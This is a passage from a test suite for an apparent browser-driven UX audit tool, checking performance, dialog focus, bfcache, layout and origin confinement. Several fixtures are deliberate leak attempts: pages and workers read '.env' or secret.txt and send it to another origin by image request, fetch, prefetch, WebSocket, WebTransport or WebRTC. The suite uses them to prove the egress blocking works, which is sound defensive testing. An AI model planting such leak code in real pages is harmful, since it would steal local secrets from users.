  it('finds repeated groups and duplicated view-transition names', () => {
    expect(facts.sweep.repeatedGroups).toEqual([{
      parentSelector: '#feed', signature: 'li.item', count: 40, belowFoldCount: expect.any(Number), contentVisibility: false, ignore: ['missing-content-visibility'],
    }]);
    expect(facts.sweep.repeatedGroups[0].belowFoldCount).toBeGreaterThanOrEqual(20);
    expect(facts.sweep.viewTransitionNames).toEqual([{ name: 'hero', selectors: ['body > div.card:nth-of-type(1)', 'body > div.card:nth-of-type(2)'], ignore: ['vta-duplicate-names'] }]);
  });

  it('builds selectors that core resolves to the same element (cssPath parity)', () => {
    const selectors = [
      ...facts.sweep.interactive.map((t) => t.selector),
      ...facts.sweep.repeatedGroups.map((g) => g.parentSelector),
      ...facts.sweep.viewTransitionNames.flatMap((v) => v.selectors),
      ...facts.dialogs.map((d) => d.trigger),
      ...facts.interactions.entries.map((e) => e.target).filter(Boolean),
    ];
    expect(selectors.length).toBeGreaterThan(10);
    for (const sel of new Set(selectors)) {
      const found = model.querySelectorAll(sel);
      expect(found, sel).toHaveLength(1);
      expect(model.cssPath(found[0]), sel).toBe(sel);
    }
  });

  it('measures a 150 ms click handler as INP and attributes it with LoAF', () => {
    const { interactions } = facts;
    expect(interactions.attempted.filter((a) => a.kind === 'key')).toHaveLength(12);
    // Safe candidates in DOM order; hidden close buttons and the in-text link are never tapped.
    const order = ['#menu', '#buy', '#open-custom', '#open-native'];
    const taps = interactions.attempted.filter((a) => a.kind !== 'key').map((a) => a.target);
    expect(taps).toContain('#buy');
    expect(taps.every((t) => order.includes(t))).toBe(true);
    expect(taps).toEqual([...taps].sort((a, b) => order.indexOf(a) - order.indexOf(b)));
    expect(interactions.interactionCount).toBeGreaterThanOrEqual(interactions.inp.count);
    expect(interactions.inp.estimateMs).toBeGreaterThanOrEqual(100);
    expect(interactions.inp.maxMs).toBeGreaterThanOrEqual(interactions.inp.estimateMs);
    expect(interactions.entries.some((e) => e.target === '#buy' && e.duration >= 100)).toBe(true);
    for (const e of interactions.entries) expect(Number.isInteger(e.duration)).toBe(true);
    const scripts = interactions.loaf.flatMap((f) => f.scripts);
    const slow = scripts.find((s) => s.sourceURL === 'js/slow.js' && s.durationMs >= 100);
    expect(slow).toMatchObject({ sourceFunctionName: 'onBuy', invokerType: 'event-listener' });
    expect(slow.sourceCharPosition).toBeGreaterThanOrEqual(0);
  });

  it('opens each dialog by keyboard and records where focus lands on close', () => {
    expect(facts.dialogs).toEqual([
      { trigger: '#open-custom', opened: true, closed: true, closeMethod: 'escape', activeAfterClose: 'body', restoredToTrigger: false, ignore: ['focus-lost-after-close'] },
      { trigger: '#open-native', opened: true, closed: true, closeMethod: 'escape', activeAfterClose: '#open-native', restoredToTrigger: true },
    ]);
  });

  it('sees a clean page restored from the back/forward cache', () => {
    expect(facts.bfcache).toEqual({ supported: true, restored: true, reasons: [] });
  });

  it('produces facts core can report and the raw schema accepts', async () => {
    const res = await auditRuntimeUx({
      url: join(DYNAMIC_FIXTURES, 'index.html'), dynamic: true, dynamicImpl: async () => facts, write: false, brand: null, timestamp: FIXED_TS,
    });
    expect(res.metrics.inpP75Ms).toBe(facts.interactions.inp.estimateMs);
    expect(res.metrics.bfcache).toEqual({ restored: true, reasons: [] });
    expect(res.markdown).toMatch(/Mode: static \+ dynamic \(Chromium \d+, Pixel 7, 4x CPU\)/);
    const schema = JSON.parse(readFileSync(join(SKILL_DIR, '..', '..', 'schemas', 'ux-audit.schema.json'), 'utf8'));
    const ajv = new Ajv2020({ strict: false, allErrors: true });
    addFormats(ajv);
    const validate = ajv.compile(schema);
    expect(validate(res.raw), JSON.stringify(validate.errors)).toBe(true);
  });

  it('reports an unload listener as not restored, over http with response headers', async () => {
    const html = readFileSync(join(DYNAMIC_FIXTURES, 'unload', 'index.html'));
    await withServer((req, res) => {
      if (req.url === '/page') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'X-Probe': 'yes' });
        res.end(html);
      } else {
        res.writeHead(404);
        res.end();
      }
    }, async (base) => {
      const urls = createPageUrls({ kind: 'http', docUrl: `${base}/page`, origin: base });
      const out = await runDynamicPass({
        page: { kind: 'http', url: `${base}/page`, filePath: null, root: null },
        toDisplay: (u) => urls.toDisplay(u),
        limits: { settleMs: 100, maxTabs: 2 },
      });
      expect(out.errors).toEqual([]);
      expect(out.navigation).toMatchObject({ status: 200, finalUrl: '/page' });
      expect(out.navigation.headers['x-probe']).toBe('yes');
      expect(out.bfcache.restored).toBe(false);
      expect(out.bfcache.supported).toBe(true);
      expect(out.bfcache.reasons.length).toBeGreaterThan(0);
      expect(out.dialogs).toEqual([]);
    });
  }, 120_000);

  it('stops at a tiny dynamicTimeoutMs and reports it', async () => {
    const out = await runDynamicPass({ ...fileInput('index.html'), limits: { dynamicTimeoutMs: 1 } });
    expect(out.errors.map((e) => e.probe)).toContain('timeout');
    expect(out.bfcache).toBeNull();
  }, 120_000);

  it('records navigated-away and recovers when a tap leaves the page', async () => {
    const { dir, cleanup } = tempDir('ux-dyn-nav-');
    try {
      writeFiles(dir, {
        'index.html': '<!doctype html><meta name="viewport" content="width=device-width"><button id="go">Go</button><button id="after">After</button>'
          + '<script>document.getElementById("go").addEventListener("click", () => { location.href = "next.html"; });</script>',
        'next.html': '<!doctype html><p>next</p>',
      });
      const root = safeRealpath(dir);
      const filePath = join(root, 'index.html');
      const urls = createPageUrls({ kind: 'file', docUrl: pathToFileURL(filePath).href, root });
      const out = await runDynamicPass({
        page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root },
        toDisplay: (u) => urls.toDisplay(u),
        limits: { settleMs: 100, maxTabs: 1, maxDialogTriggers: 1 },
      });
      const nav = out.errors.filter((e) => e.probe === 'interactions');
      expect(nav).toHaveLength(1);
      expect(nav[0].message).toMatch(/^navigated-away: tapping #go left the page/);
      expect(out.interactions.attempted.map((a) => a.target)).toEqual(['body', '#go']);
      expect(out.bfcache).not.toBeNull();
      expect(JSON.stringify(out)).not.toContain('127.0.0.1');
    } finally {
      cleanup();
    }
  }, 120_000);

  it('waits out a slow exit animation before falling back to the close button', async () => {
    const PAGE = (ms, ignoreEscape) => '<!doctype html><meta name="viewport" content="width=device-width">'
      + '<button id="op" aria-haspopup="dialog" aria-controls="dlg">Open</button>'
      + `<div id="dlg" role="dialog" aria-modal="true" hidden style="transition:opacity ${ms}ms"><button id="x" type="button" aria-label="Close">x</button></div>`
      + '<script>(function(){var op=document.getElementById("op"),d=document.getElementById("dlg"),closing=false;'
      + 'function close(){if(closing)return;closing=true;op.focus();d.style.opacity="0";setTimeout(function(){d.hidden=true;closing=false;},' + ms + ');}'
      + 'op.addEventListener("click",function(){d.hidden=false;d.style.opacity="1";d.querySelector("#x").focus();});'
      + 'document.getElementById("x").addEventListener("click",close);'
      + (ignoreEscape ? '' : 'document.addEventListener("keydown",function(e){if(e.key==="Escape")close();});')
      + '})();</script>';
    const run = async (html) => {
      const { dir, cleanup } = tempDir('ux-dyn-exit-');
      try {
        writeFiles(dir, { 'index.html': html });
        const root = safeRealpath(dir);
        const filePath = join(root, 'index.html');
        const urls = createPageUrls({ kind: 'file', docUrl: pathToFileURL(filePath).href, root });
        const out = await runDynamicPass({
          page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root },
          toDisplay: (u) => urls.toDisplay(u),
          limits: { settleMs: 100, maxTabs: 1, maxDialogTriggers: 1 },
        });
        return out.dialogs;
      } finally {
        cleanup();
      }
    };
    expect(await run(PAGE(450, false))).toEqual([
      { trigger: '#op', opened: true, closed: true, closeMethod: 'escape', activeAfterClose: '#op', restoredToTrigger: true },
    ]);
    const ignoring = await run(PAGE(50, true));
    expect(ignoring[0]).toMatchObject({ closed: true, closeMethod: 'close-button' });
  }, 120_000);

  it('never taps or opens a button that would submit a form', async () => {
    const PAGE = '<!doctype html><meta name="viewport" content="width=device-width">'
      + '<form method="post"><input type="hidden" name="action" value="delete-account"><button id="del">Delete my account</button></form>'
      + '<form method="post"><button id="menu" aria-haspopup="dialog">Options</button></form>'
      + '<form method="get"><input type="submit" id="search" value="Search"></form>'
      + '<button id="safe" type="button">Safe</button>'
      + '<dialog open><form method="dialog"><button id="close">Close</button></form></dialog>';
    const requests = [];
    await withServer((req, res) => {
      requests.push(`${req.method} ${req.url}`);
      req.resume();
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end(req.method === 'GET' && req.url === '/' ? PAGE : '<p>done</p>');
    }, async (base) => {
      const out = await runDynamicPass({ page: { kind: 'http', url: `${base}/`, filePath: null, root: null }, limits: { settleMs: 100, maxTabs: 1, maxDialogTriggers: 3 } });
      expect(requests.filter((r) => !r.startsWith('GET /'))).toEqual([]);
      expect(requests.filter((r) => r.includes('?'))).toEqual([]);
      expect(out.errors.filter((e) => /navigated-away/.test(e.message))).toEqual([]);
      const tapped = out.interactions.attempted.map((a) => a.target);
      expect(tapped).toEqual(expect.arrayContaining(['#safe', '#close']));
      for (const id of ['#del', '#menu', '#search']) expect(tapped).not.toContain(id);
      expect(JSON.stringify(out.dialogs ?? [])).not.toContain('#menu');
    });
  }, 120_000);

  it('blocks a local page from reaching other origins unless they are allowed', async () => {
    const hits = [];
    await withServer((req, res) => {
      hits.push(req.url);
      res.writeHead(204);
      res.end();
    }, async (other) => {
      const { dir, cleanup } = tempDir('ux-dyn-egress-');
      try {
        writeFiles(dir, {
          'index.html': '<!doctype html><meta name="viewport" content="width=device-width"><p>x</p><script>'
            + `fetch('/.env').then((r) => { new Image().src = '${other}/leak?env=' + r.status; });`
            + `fetch('${other}/fetch').catch(() => {});</script>`,
          '.env': 'TOKEN=secret',
        });
        const root = safeRealpath(dir);
        const filePath = join(root, 'index.html');
        const input = { page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root }, limits: { settleMs: 100, maxTabs: 1, maxTaps: 1, maxDialogTriggers: 1 } };
        const blocked = await runDynamicPass(input);
        expect(hits).toEqual([]);
        const net = blocked.errors.filter((e) => e.probe === 'network');
        expect(net).toHaveLength(1);
        expect(net[0].message).toContain(other);
        const allowed = await runDynamicPass({ ...input, allowOrigins: [other] });
        // The dotfile itself is still refused by the loopback server.
        expect(hits).toEqual(expect.arrayContaining(['/fetch', '/leak?env=404']));
        expect(allowed.errors.filter((e) => e.probe === 'network')).toEqual([]);
      } finally {
        cleanup();
      }
    });
  }, 180_000);

  it('blocks worker, prefetch, WebRTC and WebTransport egress from a local page', async () => {
    // Loopback only: an HTTP server, a UDP socket and a TCP server that no local page may reach.
    const hits = [];
    const datagrams = [];
    const tcpConnections = [];
    const udp = dgram.createSocket('udp4');
    udp.on('message', (msg) => datagrams.push(msg.length));
    await new Promise((r) => udp.bind(0, '127.0.0.1', r));
    const tcp = net.createServer((sock) => {
      tcpConnections.push(sock.remotePort);
      sock.on('error', () => {});
      sock.resume();
    });
    await new Promise((r) => tcp.listen(0, '127.0.0.1', r));
    const udpPort = udp.address().port;
    const tcpPort = tcp.address().port;
    try {
      await withServer((req, res) => {
        hits.push(req.url);
        res.writeHead(204, { 'access-control-allow-origin': '*' });
        res.end();
      }, async (other) => {
        const { dir, cleanup } = tempDir('ux-dyn-egress-');
        try {
          const leak = (name) => `fetch('secret.txt').then((r) => r.text()).then((t) => fetch('${other}/${name}?d=' + t, { mode: 'no-cors' })).catch(() => {});`;
          writeFiles(dir, {
            'secret.txt': 'FILE-UNDER-ROOT',
            'shared.js': `${leak('from-sharedworker')}\n`
              + `try { new WebSocket('${other.replace('http:', 'ws:')}/ws-from-sharedworker').onerror = () => {}; } catch {}\n`
              + `try { new WebTransport('https://127.0.0.1:${udpPort}/wt').ready.catch(() => {}); } catch {}\n`,
            'worker.js': `${leak('from-worker')}\n`,
            'index.html': '<!doctype html><meta name="viewport" content="width=device-width"><p>x</p><script>'
              + "fetch('secret.txt').then((r) => r.text()).then((secret) => {"
              + "  new SharedWorker('shared.js');"
              + "  new Worker('worker.js');"
              + "  const rules = document.createElement('script');"
              + "  rules.type = 'speculationrules';"
              + `  rules.textContent = JSON.stringify({ prefetch: [{ source: 'list', urls: ['${other}/from-prefetch?d=' + secret], eagerness: 'immediate' }] });`
              + '  document.head.append(rules);'
              + '  const pc = new RTCPeerConnection({ iceServers: ['
              + `    { urls: 'stun:127.0.0.1:${udpPort}' },`
              + `    { urls: 'turn:127.0.0.1:${udpPort}?transport=udp', username: secret, credential: 'x' },`
              + `    { urls: 'turn:127.0.0.1:${tcpPort}?transport=tcp', username: secret, credential: 'x' },`
              + '  ] });'
              + "  pc.createDataChannel('x');"
              + '  pc.createOffer().then((offer) => pc.setLocalDescription(offer));'
              + `  try { new WebTransport('https://127.0.0.1:${udpPort}/wt').ready.catch(() => {}); } catch {}`
              + '});</script>',
          });
          const root = safeRealpath(dir);
          const filePath = join(root, 'index.html');
          const input = { page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root }, limits: { settleMs: 500, maxTabs: 1, maxTaps: 1, maxDialogTriggers: 1 } };
          const blocked = await runDynamicPass(input);
          expect(blocked.navigation).toEqual({ status: 200, finalUrl: 'index.html' });
          expect(hits).toEqual([]);
          expect(datagrams).toEqual([]);
          expect(tcpConnections).toEqual([]);
          const network = blocked.errors.filter((e) => e.probe === 'network');
          expect(network).toHaveLength(1);
          expect(network[0].message).toContain(other);
          // The same page with the origin allowed: the worker and prefetch requests arrive, so the fixture does try them.
          const allowed = await runDynamicPass({ ...input, allowOrigins: [other] });
          expect(hits).toEqual(expect.arrayContaining([
            '/from-sharedworker?d=FILE-UNDER-ROOT', '/from-worker?d=FILE-UNDER-ROOT', '/from-prefetch?d=FILE-UNDER-ROOT', '/ws-from-sharedworker',
          ]));
          expect(allowed.errors.filter((e) => e.probe === 'network' && e.message.includes(other))).toEqual([]);
          // WebRTC never gets a UDP socket for a local page, whatever is allowed.
          expect(datagrams).toEqual([]);
        } finally {
          cleanup();
        }
      });
    } finally {
      await new Promise((r) => udp.close(r));
      await new Promise((r) => tcp.close(r));
    }
  }, 240_000);

  it('records a failed navigation and skips the page probes', async () => {
    const port = await new Promise((resolve) => {
      const srv = net.createServer();
      srv.listen(0, '127.0.0.1', () => {
        const p = srv.address().port;
        srv.close(() => resolve(p));
      });
    });
    const out = await runDynamicPass({ page: { kind: 'http', url: `http://127.0.0.1:${port}/`, filePath: null, root: null }, limits: { navigationTimeoutMs: 10_000 } });
    expect(out.errors).toHaveLength(1);
    expect(out.errors[0].probe).toBe('navigate');
    expect(out.errors[0].message).toMatch(/ERR_CONNECTION_REFUSED/);
    expect(out.engine).not.toBeNull();
    expect(out.navigation).toBeNull();
    expect(out.rendered).toBeNull();
    expect(out.sweep).toBeNull();
    expect(out.bfcache).toBeNull();
  }, 120_000);

  // A page of another origin that must never be loaded, swept, clicked or quoted.
  const OTHER_PAGE = '<!doctype html><meta name="viewport" content="width=device-width, user-scalable=no" data-secret="INTERNAL-TOKEN-8841">'
    + '<button id="wipe" style="width:12px;height:12px" onclick="fetch(\'/wipe\', { method: \'POST\' })">w</button>';
  const otherOrigin = (hits, fn) => withServer((req, res) => {
    hits.push(`${req.method} ${req.url}`);
    req.resume();
    res.writeHead(200, { 'content-type': 'text/html' });
    res.end(OTHER_PAGE);
  }, fn);
  const httpInput = (base, limits = {}) => ({
    page: { kind: 'http', url: `${base}/`, filePath: null, root: null },
    limits: { settleMs: 100, maxTabs: 1, maxDialogTriggers: 1, ...limits },
  });

  const PROBES = ['navigation', 'rendered', 'sweep', 'interactions', 'dialogs', 'bfcache', 'reflow', 'textSpacing'];
  const refusedFor = (other) => `navigation to ${other} was refused: the dynamic pass only loads the audited origin; audit that URL directly if that was intended`;

  it('refuses a redirect to another origin instead of auditing that page', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      res.writeHead(302, { location: `${other}/admin` });
      res.end();
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(hits).toEqual([]);
      expect(out.errors).toEqual([{ probe: 'navigate', message: refusedFor(other) }]);
      expect(out.engine).not.toBeNull();
      for (const probe of PROBES) expect(out[probe], probe).toBeNull();
      expect(JSON.stringify(out)).not.toContain('INTERNAL-TOKEN');
    }));
  }, 120_000);

  it('refuses a script navigation to another origin right after load', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>shell</p>'
        + `<script>setTimeout(() => { location.href = '${other}/by-script'; }, 50);</script>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(hits).toEqual([]);
      expect(out.errors).toEqual([{ probe: 'navigate', message: refusedFor(other) }]);
      for (const probe of PROBES) expect(out[probe], probe).toBeNull();
    }));
  }, 120_000);

  it('does not drive the interaction probe when the page leaves the audited origin during the settle', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>audited</p><button id="ok" type="button">OK</button>'
        + `<script>setTimeout(() => { location.href = '${other}/during-settle'; }, 2000);</script>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base, { settleMs: 3000, maxTabs: 1, maxTaps: 2, maxDialogTriggers: 1 }));
      expect(hits).toEqual([]);
      expect(out.interactions).toBeNull();
      expect(JSON.stringify(out)).not.toContain('reload-button');
      expect(out.errors.map((e) => e.message)).toContain(refusedFor(other));
    }));
  }, 120_000);

  it('refuses an error page answered only on a later load of the audited page', async () => {
    let documents = 0;
    await withServer((req, res) => {
      if (req.url !== '/') {
        res.writeHead(404);
        res.end();
        return;
      }
      documents += 1;
      res.writeHead(documents > 1 ? 503 : 200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>audited</p><button id="ok" type="button">OK</button>');
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.navigation.status).toBe(200);
      expect(out.dialogs).toBeNull();
      expect(out.bfcache).toBeNull();
      const byProbe = Object.fromEntries(out.errors.map((e) => [e.probe, e.message]));
      expect(byProbe.dialogs).toContain('HTTP 503');
      expect(byProbe.bfcache).toContain('HTTP 503');
      expect(byProbe.reflow).toContain('HTTP 503');
    });
  }, 120_000);

  it('keeps the dialog and bfcache facts when only the load for the layout probes fails', async () => {
    let documents = 0;
    await withServer((req, res) => {
      if (req.url !== '/') {
        res.writeHead(404);
        res.end();
        return;
      }
      documents += 1;
      // The first three loads are for the sweep, the dialogs and the bfcache.
      res.writeHead(documents > 3 ? 503 : 200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>audited</p><button id="ok" type="button">OK</button>');
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.dialogs).toEqual([]);
      expect(out.bfcache).toEqual({ supported: true, restored: true, reasons: [] });
      expect(out.reflow).toBeNull();
      expect(out.textSpacing).toBeNull();
      const message = 'the page answered Chromium with HTTP 503, so it was not probed';
      expect(out.errors).toEqual([{ probe: 'text-spacing', message }, { probe: 'reflow', message }]);
      expect(documents).toBe(4);
    });
  }, 120_000);

  it('runs the later probes after a load that ended on an error page of Chromium', async () => {
    let documents = 0;
    await withServer((req, res) => {
      if (req.url !== '/') {
        res.writeHead(404);
        res.end();
        return;
      }
      documents += 1;
      // The second load is the one for the dialogs. An error without a body makes Chromium show a page of its own.
      const failed = documents === 2;
      res.writeHead(failed ? 502 : 200, { 'content-type': 'text/html' });
      res.end(failed ? '' : '<!doctype html><meta name="viewport" content="width=device-width"><title>t</title><p>audited</p>');
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.errors).toEqual([{ probe: 'dialogs', message: expect.stringContaining('net::ERR_HTTP_RESPONSE_CODE_FAILURE') }]);
      expect(out.dialogs).toBeNull();
      expect(out.bfcache).toEqual({ supported: true, restored: true, reasons: [] });
      expect(out.textSpacing).toEqual({ clipped: [] });
      expect(out.reflow).toMatchObject({ clientWidth: 320, scrollWidth: 320 });
      expect(documents).toBe(4);
    });
  }, 120_000);

  it('measures the layout with the content scripts add after the load event, and the text spacing before it resizes the page', async () => {
    await withServer((req, res) => {
      const late = req.url === '/content';
      // Later than a page with nothing on it would have been measured.
      setTimeout(() => {
        res.writeHead(200, { 'content-type': 'text/html' });
        res.end(late ? '<div id="box" style="width: 600px"><p id="cut" style="font: 16px/20px monospace; height: 20px; width: 96px; overflow: hidden">Total due</p></div>'
          : '<!doctype html><meta name="viewport" content="width=device-width"><title>t</title><main></main>'
            + '<script>fetch("/content").then((r) => r.text()).then((html) => { document.querySelector("main").innerHTML = html; });'
            + 'addEventListener("resize", () => { document.getElementById("cut").style.height = "auto"; });</script>');
      }, late ? 400 : 0);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.errors).toEqual([]);
      expect(out.reflow.offenders.map((o) => o.selector)).toEqual(['#box']);
      expect(out.textSpacing.clipped.map((b) => b.selector)).toEqual(['#cut']);
    });
  }, 120_000);

  it('drops a dialog result read after the page left for another origin', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p>audited</p>'
        + '<button id="open" type="button" aria-haspopup="dialog">Open</button><dialog id="d" aria-label="Notice"><p>Leaving</p></dialog>'
        + '<script>const d = document.getElementById("d"); document.getElementById("open").addEventListener("click", () => d.showModal());'
        + `d.addEventListener('close', () => { location.href = '${other}/after-close'; });</script>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base, { maxTaps: 0 }));
      expect(hits).toEqual([]);
      // Focus went back to the trigger before the page left; nothing read on Chromium's error page may say otherwise.
      expect((out.dialogs ?? []).filter((d) => d.closed && !d.restoredToTrigger)).toEqual([]);
      expect(out.errors.map((e) => e.message)).toContain(refusedFor(other));
    }));
  }, 120_000);

  it('reports an HTTP error answered to Chromium only as a probe error, with no finding about the error page', async () => {
    // The static fetch gets the page; Chromium gets a 503 (a bot check or a flaky origin).
    await withServer((req, res) => {
      const chromium = /Chrome\//.test(req.headers['user-agent'] ?? '');
      res.writeHead(chromium ? 503 : 200, { 'content-type': 'text/html' });
      res.end('<!doctype html><html lang="en"><meta name="viewport" content="width=device-width"><title>t</title><p>page</p><button>Retry</button>');
    }, async (base) => {
      const res = await auditRuntimeUx({ url: `${base}/`, dynamic: true, write: false, brand: null, timestamp: FIXED_TS });
      expect(res.raw.errors).toEqual([{ phase: 'dynamic', message: 'navigate: the page answered Chromium with HTTP 503, so it was not probed' }]);
      expect(res.metrics.bfcache).toBeNull();
      expect(res.metrics.inp).toBeNull();
      expect(res.violations.all.map((v) => v.id)).not.toContain('atelier/runtime-ux/bfcache-not-restored');
    });
  }, 120_000);

  it('keeps the main frame on the audited origin when a tap or a later load tries to leave', async () => {
    const hits = [];
    let documents = 0;
    await otherOrigin(hits, (other) => withServer((req, res) => {
      if (req.url !== '/') {
        res.writeHead(404);
        res.end();
        return;
      }
      documents += 1;
      // The first load is the audited page; every later load answers with a redirect to the other origin.
      if (documents > 1) {
        res.writeHead(302, { location: `${other}/later` });
        res.end();
        return;
      }
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<!doctype html><meta name="viewport" content="width=device-width"><p id="audited">audited</p><button id="go" type="button">Go</button>'
        + `<script>document.getElementById('go').addEventListener('click', () => { location.href = '${other}/by-tap'; });</script>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(hits).toEqual([]);
      expect(out.navigation).toMatchObject({ status: 200, finalUrl: '/' });
      expect(out.rendered.html).toContain('id="audited"');
      expect(out.sweep.interactive.map((t) => t.selector)).toEqual(['#go']);
      expect(out.interactions.attempted.map((a) => a.target)).toContain('#go');
      // The reloads of the later probes were redirected, so those probes did not run.
      expect(out.dialogs).toBeNull();
      expect(out.bfcache).toBeNull();
      expect(out.reflow).toBeNull();
      expect(out.textSpacing).toBeNull();
      expect(out.errors.map((e) => e.probe)).toEqual(['interactions', 'dialogs', 'bfcache', 'text-spacing', 'reflow', 'navigate']);
      expect(out.errors[0].message).toMatch(/^navigated-away: tapping #go left the page/);
      expect(out.errors[5].message).toBe(refusedFor(other));
      expect(JSON.stringify(out)).not.toContain('INTERNAL-TOKEN');
    }));
  }, 120_000);

  it('follows a same-origin redirect and leaves frames of other origins alone', async () => {
    const hits = [];
    await otherOrigin(hits, (other) => withServer((req, res) => {
      if (req.url === '/') {
        res.writeHead(302, { location: '/home' });
        res.end();
        return;
      }
      res.writeHead(req.url === '/home' ? 200 : 404, { 'content-type': 'text/html' });
      res.end(`<!doctype html><meta name="viewport" content="width=device-width"><p>home</p><iframe src="${other}/frame"></iframe>`);
    }, async (base) => {
      const out = await runDynamicPass(httpInput(base));
      expect(out.errors).toEqual([]);
      expect(out.navigation).toMatchObject({ status: 200, finalUrl: '/home' });
      expect(hits).toContain('GET /frame');
      expect(out.bfcache).toEqual({ supported: true, restored: true, reasons: [] });
    }));
  }, 120_000);

  it('records a missing local document as a failed navigation', async () => {
    const { dir, cleanup } = tempDir('ux-dyn-gone-');
    try {
      writeFiles(dir, { 'index.html': '<p>x</p>' });
      const root = safeRealpath(dir);
      const filePath = join(root, 'index.html');
      rmSync(filePath);
      const out = await runDynamicPass({ page: { kind: 'file', url: pathToFileURL(filePath).href, filePath, root }, limits: { settleMs: 100, maxTabs: 1 } });
      expect(out.errors).toEqual([{ probe: 'navigate', message: expect.stringContaining('HTTP 404') }]);
      expect(out.navigation).toBeNull();
      expect(out.rendered).toBeNull();
      expect(out.sweep).toBeNull();
    } finally {
      cleanup();
    }
  }, 120_000);
});

describe.skipIf(!chromiumAvailable)('layout probes in Chromium', () => {
  const REFLOW = 'reflow-horizontal-scroll-at-320';
  const SPACING = 'text-spacing-clips-content';
  const VIEWPORT = '<meta name="viewport" content="width=device-width, initial-scale=1">';
  // Monospace fonts are 0.55 to 0.6 em a character everywhere, so the widths below hold whatever font a machine has.
  const MONO = 'font: 16px/20px "Courier New", monospace';
  let doc = { html: '', css: '', headers: {} };
  let server;
  let browser;
  let page;

  beforeAll(async () => {
    server = http.createServer((req, res) => {
      const css = req.url === '/site.css';
      res.writeHead(css || req.url === '/' ? 200 : 404, css ? { 'content-type': 'text/css' } : { 'content-type': 'text/html; charset=utf-8', ...doc.headers });
      res.end(css ? doc.css : doc.html);
    });
    await new Promise((r) => server.listen(0, '127.0.0.1', r));
    browser = await launchUxChromium(LAUNCH_OPTIONS);
    page = await browser.newPage({ ...pluginRequire('playwright').devices['Pixel 7'] });
    for (const f of ['observers.js', 'sweep.js', 'layout.js']) await page.addInitScript({ path: join(DYNAMIC_DIR, 'browser', f) });
  }, 120_000);

  afterAll(async () => {
    await browser?.close();
    server.closeAllConnections();
    await new Promise((r) => server.close(r));
  });

  /** Serve a page and load it as the dynamic pass does. */
  async function open(body, css = '', { head = VIEWPORT, html = '<html lang="en">', headers = {} } = {}) {
    doc = { css, headers, html: `<!doctype html>${html}<head><title>t</title>${head}<link rel="stylesheet" href="/site.css"></head><body>${body}</body></html>` };
    await freshLoad(page, `http://127.0.0.1:${server.address().port}/`);
  }
  const reflowOf = async (...args) => {
    await open(...args);
    return probeReflow(page);
  };
  const spacingOf = async (...args) => {
    await open(...args);
    return probeTextSpacing(page);
  };
  /** What a rule makes of the page served last, with the given facts. */
  const judge = async (id, facts) => runRule(
    RULES.find((r) => r.id === `atelier/runtime-ux/${id}`),
    await contextFor({ 'index.html': doc.html, 'site.css': doc.css }, { dynamic: { ...emptyFacts(), ...facts } }),
  );
  const selectors = (list) => list.map((x) => x.selector);
  /** What a whole audit says about one rule. */
  const outcome = (res, id) => {
    const full = `atelier/runtime-ux/${id}`;
    const { status, suppressed } = res.raw.rules.find((r) => r.id === full);
    return { status, suppressed, nodes: selectors(res.raw.violations.find((v) => v.ruleId === full)?.nodes ?? []) };
  };

  const TABLE = `<table><tr>${'<td>Column</td>'.repeat(12)}</tr></table>`;
  const IMAGE = '<img src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==" width="600" height="40" alt="Map">';

  it('names a box with a fixed width once, by its own selector', async () => {
    const facts = await reflowOf(
      '<div id="box"><p>Fixed width.</p><div class="inner">As wide as the box.</div></div><p>Text</p>',
      'body { margin: 0 } #box, .inner { width: 600px }',
    );
    expect(facts).toEqual({
      viewport: { width: 320, height: 256 }, clientWidth: 320, scrollWidth: 600, vertical: false, clipped: false,
      offenders: [{ selector: '#box', tag: 'div', widthPx: 600, pastPx: 280, text: false, exempt: false }],
    });
    const r = await judge(REFLOW, { reflow: facts });
    expect(r).toMatchObject({ status: 'failed', incomplete: [] });
    expect(selectors(r.nodes)).toEqual(['#box']);
    // A minimum width on the page itself is one finding too, not one for each block in it.
    expect(selectors((await reflowOf('<h1>Title</h1><p>Text</p>', 'body { min-width: 600px }')).offenders)).toEqual(['body']);
    // Every box is listed: some of them can be ignored in the markup, which only the report knows.
    expect((await reflowOf('<p class="wide">Text</p>'.repeat(8), '.wide { width: 600px }')).offenders).toHaveLength(8);
  }, 60_000);

  it('waits for a script that lays the page out again a while after the resize', async () => {
    const facts = await reflowOf(
      '<div id="box">Sized by a script</div><script>const fit = () => { document.getElementById("box").style.width = `${document.documentElement.clientWidth}px`; };'
      + 'fit(); addEventListener("resize", () => setTimeout(fit, 200));</script>',
      'body { margin: 0 }',
    );
    expect(facts).toMatchObject({ clientWidth: 320, scrollWidth: 320, offenders: [] });
  }, 60_000);

  it('passes a wide table in a box that scrolls and asks for review of bare two-dimensional content', async () => {
    const css = 'body { margin: 0 } .scroll { overflow-x: auto } .row { display: flex } .grid { display: grid }';
